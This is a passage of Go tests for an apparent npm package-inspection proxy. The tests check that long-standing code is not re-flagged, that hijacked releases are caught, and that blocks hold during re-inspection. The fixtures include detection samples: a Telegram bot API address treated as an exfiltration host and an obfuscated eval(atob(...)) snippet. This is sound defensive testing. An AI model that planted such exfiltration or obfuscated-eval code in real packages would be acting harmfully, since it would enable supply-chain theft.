	// Moving up never reopens finished work.
	w.s.enqueueUrgent(t.Context(), "npm", "urgent", []string{"1.0.1"})
	w.s.db.QueryRow(`SELECT status FROM inspections WHERE name='urgent' AND version='1.0.1'`).Scan(&status)
	if status != "done" {
		t.Fatalf("status changed to %s", status)
	}
}

func establishedHistory(latest map[string]string, previous map[string]string) []npmRel {
	return []npmRel{
		{"1.0.0", 900, previous}, {"1.1.0", 800, previous}, {"1.2.0", 700, previous}, {"1.3.0", 600, previous},
		{"1.4.0", 60, previous}, {"1.5.0", 2, latest},
	}
}

// Long-standing code in an established package is a feature. A sudden change is what matters.
func TestEstablishedPackagesOnlyCountWhatsNew(t *testing.T) {
	telegram := map[string]string{"handler.js": `const API = "https://api.telegram.org/bot"`}
	inspect := func(w *world, name, version string) []finding {
		t.Helper()
		w.s.enqueueInspections(t.Context(), "npm", name, []string{version})
		if err := w.s.runInspections(t.Context()); err != nil {
			t.Fatal(err)
		}
		var body string
		w.s.db.QueryRow(`SELECT new_findings FROM inspections WHERE name=? AND version=?`, name, version).Scan(&body)
		var out []finding
		json.Unmarshal([]byte(body), &out)
		return out
	}
	w := newWorld(t)
	w.addNPMArchive("steady", establishedHistory(telegram, telegram))
	if got := inspect(w, "steady", "1.5.0"); len(got) != 0 {
		t.Fatalf("a long-standing feature was flagged: %+v", got)
	}

	// The same package, hijacked: the address turns up in this release.
	w = newWorld(t)
	w.addNPMArchive("hijacked", establishedHistory(telegram, map[string]string{"handler.js": "ok"}))
	if got := findRules(inspect(w, "hijacked", "1.5.0")); got != "exfil-host" {
		t.Fatalf("a hijack shows up as a change, got %q", got)
	}

	// A young package repeating it stays flagged, so a second release can't hide behind the first.
	w = newWorld(t)
	w.addNPMArchive("young", []npmRel{{"1.0.0", 60, telegram}, {"1.1.0", 2, telegram}})
	if got := findRules(inspect(w, "young", "1.1.0")); got != "exfil-host" {
		t.Fatalf("young package, got %q", got)
	}
}

// Results from before the rules changed are looked at again, without losing protection meanwhile.
func TestReinspectionKeepsProtectionAndDoesntRealert(t *testing.T) {
	w := newWorld(t)
	evil := map[string]string{"x.js": `eval(atob("a"))`}
	w.addNPMArchive("demo", []npmRel{{"1.0.0", 60, map[string]string{"x.js": "ok"}}, {"1.1.0", 30, evil}})
	hooks := w.webhookCapture()
	w.s.enqueueInspections(t.Context(), "npm", "demo", []string{"1.1.0"})
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	select {
	case <-hooks:
	case <-time.After(5 * time.Second):
		t.Fatal("no first alert")
	}
	w.setRule("suspicious-code", modeBlock, "high")
	if code, _ := w.get("/npm/demo/-/demo-1.1.0.tgz"); code != 403 {
		t.Fatalf("blocked: %d", code)
	}
	if _, err := w.s.db.Exec(`UPDATE inspections SET status='queued', attempts=0 WHERE status='done' AND new_findings<>'[]'`); err != nil {
		t.Fatal(err)
	}
	if code, _ := w.get("/npm/demo/-/demo-1.1.0.tgz"); code != 403 {
		t.Fatalf("a block lapsed while waiting to be looked at again: %d", code)
	}
	if err := w.s.runInspections(t.Context()); err != nil {
		t.Fatal(err)
	}
	select {
	case msg := <-hooks:
		t.Fatalf("alerted twice about the same finding: %s", msg)
	case <-time.After(300 * time.Millisecond):
	}
	if code, _ := w.get("/npm/demo/-/demo-1.1.0.tgz"); code != 403 {
		t.Fatalf("still flagged afterwards: %d", code)
	}
}
